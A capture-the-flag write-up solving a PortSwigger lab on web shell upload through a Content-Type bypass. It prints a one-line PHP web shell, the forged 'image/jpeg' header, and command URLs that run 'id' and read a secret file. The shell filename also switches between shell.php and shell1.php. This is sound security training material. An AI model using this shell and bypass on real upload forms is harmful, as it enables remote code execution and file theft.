# Lab 2: Web Shell Upload via Content-Type Restriction Bypass

**Platform:** PortSwigger Web Security Academy

**Category:** File Upload Vulnerabilities (APPRENTICE)

<img width="991" height="215" alt="image" src="https://github.com/user-attachments/assets/9ec6a6b8-c436-4eb4-8d83-c78f49d5e96e" />


## Lab Description

This lab contains a vulnerable image upload function. It attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this.

To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file /home/carlos/secret. Submit this secret using the button provided in the lab banner.

You can log in to your own account using the following credentials: wiener:peter 


## Steps

### 1. Finding the File Upload Functionality

First, I logged in to my account using the provided credentials:

```text
Username: wiener
Password: peter
```

After logging in, I navigated to the account page and found the Upload your avatar functionality.

I uploaded any image and intercepted the upload request using Burp Suite.

### 2. Testing the Content-Type Restriction

I first attempted to upload a PHP web shell by modifying the filename:

```
filename="shell1.php"
```

I also changed the Content-Type header to:

```
Content-Type: application/x-httpd-php
```

However, the server rejected the request with a 403 Forbidden response.

This indicated that the application was checking the uploaded file's Content-Type to restrict unexpected file types.

### 3. Bypassing the Content-Type Restriction

Since the application relied on the Content-Type header, I decided to change the Content-Type to match an accepted image format.

I modified the request as follows:

**Filename:**

```
filename="shell.php"
```

**Content-Type:**

```
Content-Type: image/jpeg
```

Then, I replaced the original image content with the following PHP web shell:

```
<?php system($_GET['cmd']); ?>
```

The important difference was that the file still had a .php extension, but its Content-Type header claimed that it was a JPEG image.

I forwarded the modified request to the server.

**Server Response:**

```
HTTP/2 200 OK
.....
The file avatars/shell1.php has been uploaded.
```

The server accepted the PHP file because the application trusted the user-controllable Content-Type header.

<img width="1139" height="461" alt="image" src="https://github.com/user-attachments/assets/dc26b317-70e5-48e1-ac2d-bc82ff26794c" />


### 4. Accessing the Uploaded Web Shell

After successfully uploading the file, I returned to my profile page and opened my profile picture in a new tab.

I modified the URL to execute a simple system command:

```text
/files/avatars/shell.php?cmd=id
```

The complete URL was:

```text
https://[your_id].web-security-academy.net/files/avatars/shell1.php?cmd=id
```

The server executed the PHP code and returned the output of the id command.

This confirmed that the uploaded file was being executed by the server, resulting in Remote Code Execution (RCE).

### 5. Retrieving the Secret

Since the web shell allowed me to execute system commands, I used the following command to read the target file:

```bash
cat /home/carlos/secret
```

I passed the command through the cmd URL parameter:

```text
https://[your_id].web-security-academy.net/files/avatars/shell.php?cmd=cat+/home/carlos/secret
```

The server returned the contents of the secret file.

<img width="1390" height="286" alt="image" src="https://github.com/user-attachments/assets/fe121675-c958-42eb-92f8-028e1ea2b817" />


Finally, I copied the returned secret and submitted it using the Submit solution button in the lab banner.

Alhamdulillah, the lab was solved successfully!

<img width="1856" height="311" alt="image" src="https://github.com/user-attachments/assets/9e0ec58c-6c4c-4900-9f8a-cf369ec8f4d8" />


---

**Lab Link:** [Open the lab](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass)

See you in the next lab solution, In sha Allah!

سبحانك اللهم وبحمدك، أشهد أن لا إله إلا أنت، أستغفرك وأتوب إليك.
